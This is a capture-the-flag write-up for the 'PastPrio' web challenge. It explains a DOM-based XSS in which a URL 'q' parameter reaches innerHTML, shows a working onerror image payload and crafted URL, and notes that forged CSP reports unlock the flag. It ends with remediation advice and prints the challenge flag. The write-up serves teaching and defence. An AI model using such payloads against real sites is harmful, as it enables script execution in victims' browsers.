
# PastPrio — Writeup

**Category:** Web  
**Difficulty:** Medium  
**Vulnerability:** DOM-Based XSS / CSP Report-Only Abuse  
**Target:** https://d681e3c2-8469-pastprio-a8680.mystery-challenges.webverselabs-pro.com/  
**Flag:** `WEBVERSE{c8bffdfe1a92e077d40dc5820494c510}`

## 1. Overview

PastPrio is a simulated live salesroom application for Halvorsen & Roe.

The application allows bidders to select a lot and filter the available lots. Both the selected lot and filter term are synchronized with the browser's address bar using the History API.

This makes it possible to share a URL and allow another user to open the same salesroom view.

However, the application trusts URL parameters and inserts the filter term directly into an HTML element using `innerHTML`.

An attacker can craft a malicious URL containing JavaScript-capable HTML in the `q` parameter. When the victim opens the link, the application renders the payload and executes it.

The challenge uses a `Content-Security-Policy-Report-Only` header as an execution-detection mechanism. The browser reports the inline-script violation, and the backend uses the report to unlock the flag.

**Vulnerability Chain:**

1. Identify the URL-synchronized salesroom state.
2. Find the unsafe `innerHTML` sink in `render()`.
3. Inject an HTML payload through the `q` parameter.
4. Trigger JavaScript execution when the page loads.
5. Generate a CSP violation report.
6. Retrieve the flag through the session status endpoint.

## 2. Reconnaissance

The homepage and catalogue contain links to the live salesroom, for example:

```text
/room/?lot=214
```

The salesroom loads the following JavaScript files:

```html
<script src="/lots.js.php"></script>
<script src="/static/app.js"></script>
<script src="/static/poll.js"></script>
```

The relevant response headers include:

```http
Set-Cookie: pp_sid=...; HttpOnly; SameSite=Lax

Content-Security-Policy-Report-Only: default-src 'self'; script-src 'self'; style-src 'self'; font-src 'self'; img-src 'self' data:; report-uri /__csp-report.php
```

The session cookie is named `pp_sid`.

### Status polling

The frontend script `/static/poll.js` periodically checks:

```text
/__status.php
```

The relevant behavior is equivalent to:

```javascript
fetch("/__status.php", { credentials: "include" })
  .then(function (d) {
    if (d && d.solved && d.flag) {
      reveal(d.flag);
    }
  });
```

Once the backend marks the current session as solved, the frontend reveals the flag.

This suggested that the browser needed to trigger an observable event that the server could associate with the current session.

## 3. Vulnerability Analysis

### 3.1. URL parameters control application state

The relevant code in `/static/app.js` reads query parameters:

```javascript
function params() {
  return new URLSearchParams(location.search);
}
```

The `render()` function retrieves the selected lot and filter term:

```javascript
function render() {
  var p = params();
  var id = p.get("lot") || Object.keys(LOTS)[0];

  paintLot(id);

  if (filter) filter.value = p.get("q") || "";

  if (!banner) return;

  var q = p.get("q");

  if (q === null || q === "") {
    banner.hidden = true;
    banner.innerHTML = "";
  } else {
    banner.hidden = false;
    banner.innerHTML = 'Showing lots matching &ldquo;' + q + '&rdquo;';
  }
}
```

The critical line is:

```javascript
banner.innerHTML = 'Showing lots matching &ldquo;' + q + '&rdquo;';
```

The `q` parameter is user-controlled, but it is inserted directly into `innerHTML` without sanitization or output encoding.

Consequently, an attacker can inject HTML markup and executable event handlers through the URL.

### 3.2. History API behavior

The application uses the History API to synchronize the selected lot and filter term with the address bar.

Selecting a lot:

```javascript
function selectLot(id) {
  var p = params();
  p.set("lot", id);

  history.pushState(
    { lot: id, q: p.get("q") || "" },
    "",
    "?" + p.toString()
  );

  render();
}
```

Applying a filter:

```javascript
function applyFilter(term) {
  var p = params();
  p.set("q", term);

  history.replaceState(
    { lot: p.get("lot"), q: term },
    "",
    "?" + p.toString()
  );

  render();
}
```

The application also renders again when browser history changes:

```javascript
window.addEventListener("popstate", render);
render();
```

The important weakness is that `render()` reads directly from `location.search` and treats the URL as trusted application state.

An attacker does not need to interact with the filter form. A crafted URL is enough to supply the malicious value before the initial render.

## 4. Exploitation

### Step 1 — Craft a malicious URL

The vulnerable parameter is:

```text
q
```

A simple payload uses an image with an invalid source and an inline error handler:

```html
<img src=x onerror="document.title='XSS_PWNED'">
```

The complete challenge URL is:

```text
https://d681e3c2-8469-pastprio-a8680.mystery-challenges.webverselabs-pro.com/room/?q=<img src=x onerror="document.title='XSS_PWNED'">
```

### Step 2 — Open the URL in a browser

When the browser loads the salesroom:

1. `render()` executes during the initial page load.
2. The application reads the attacker-controlled `q` parameter.
3. The payload is concatenated into the results banner.
4. `innerHTML` interprets the injected image element.
5. The invalid image source triggers the `onerror` handler.
6. JavaScript executes in the salesroom's origin.

The browser document title changes to:

```text
XSS_PWNED
```

This confirms JavaScript execution.

### Step 3 — Trigger the CSP violation report

The salesroom uses:

```http
Content-Security-Policy-Report-Only: default-src 'self'; script-src 'self'; ...
```

The inline event handler violates:

```text
script-src 'self'
```

However, because the policy is Report-Only, the browser does not block the handler.

Instead, it:

- Executes the injected JavaScript.
- Records the CSP violation.
- Sends a report to `/__csp-report.php`.

The report is submitted using the browser's CSP reporting mechanism and contains information such as:

```json
{
  "csp-report": {
    "violated-directive": "script-src",
    "effective-directive": "script-src",
    "blocked-uri": "inline"
  }
}
```

The backend associates the received report with the current `pp_sid` session and marks it as solved.

### Step 4 — Retrieve the flag

The polling script continues requesting:

```text
/__status.php
```

After the CSP report is processed, the endpoint returns:

```json
{
  "solved": true,
  "flag": "WEBVERSE{c8bffdfe1a92e077d40dc5820494c510}"
}
```

The solve banner becomes visible on the salesroom page.

The behavior was confirmed using headless Chrome with Selenium:

- The document title changed to `XSS_PWNED`.
- The CSP report was submitted.
- The solve banner displayed the flag.
- `/__status.php` returned `solved: true`.

## 5. CSP Report Trust Analysis

The challenge's solve mechanism relies on a CSP violation report.

Further testing confirmed that submitting a forged report with the correct `pp_sid` cookie also causes the session to become solved.

This means the backend cannot distinguish a genuine browser-generated CSP report from a manually constructed request.

The intended exploitation path is the DOM XSS payload, which naturally generates the report. However, the report endpoint itself is not a reliable proof of JavaScript execution.

**Important distinction:** CSP reporting is a monitoring mechanism, not an authentication or execution-verification mechanism.

## 6. Root Cause

The vulnerability consists of three related weaknesses:

1. **DOM-Based XSS:** The application inserts user-controlled URL parameters into `innerHTML` without proper encoding.
2. **Untrusted URL state:** The application assumes values in `location.search` represent trusted state previously written by its own History API operations.
3. **Report-Only CSP:** Inline JavaScript is reported but not blocked, allowing the injected event handler to execute.

The core vulnerability is the unsafe HTML sink in `render()`.

## 7. Remediation

### 1. Use textContent instead of innerHTML

The vulnerable code:

```javascript
banner.innerHTML = 'Showing lots matching &ldquo;' + q + '&rdquo;';
```

Should be replaced with:

```javascript
banner.textContent = 'Showing lots matching "' + q + '"';
```

This treats the filter term as plain text instead of HTML.

### 2. Treat URL parameters as untrusted input

Validate and normalize query parameters every time the application reads them.

Do not assume that `location.search`, `history.state`, or values previously written using `pushState()` and `replaceState()` are trusted.

### 3. Enforce Content Security Policy

Use an enforcing CSP header rather than Report-Only:

```http
Content-Security-Policy: default-src 'self'; script-src 'self'; object-src 'none'; base-uri 'none'
```

Avoid `unsafe-inline` for scripts and use nonces or hashes when inline scripts are necessary.

### 4. Do not trust CSP reports as execution proof

CSP reports are client-generated and can be forged.

Use them for monitoring and security diagnostics, not as proof that a particular JavaScript payload executed.

## 8. Key Takeaways

- URL parameters can become dangerous DOM injection sources.
- `innerHTML` should not be used to render untrusted text.
- History API operations do not make URL parameters trustworthy.
- Stored or reflected data is not the only source of DOM XSS; URL-based state can also create the vulnerability.
- CSP Report-Only records violations without preventing execution.
- CSP reports should never be treated as trustworthy proof of script execution.

## 9. Flag

```text
WEBVERSE{c8bffdfe1a92e077d40dc5820494c510}
```
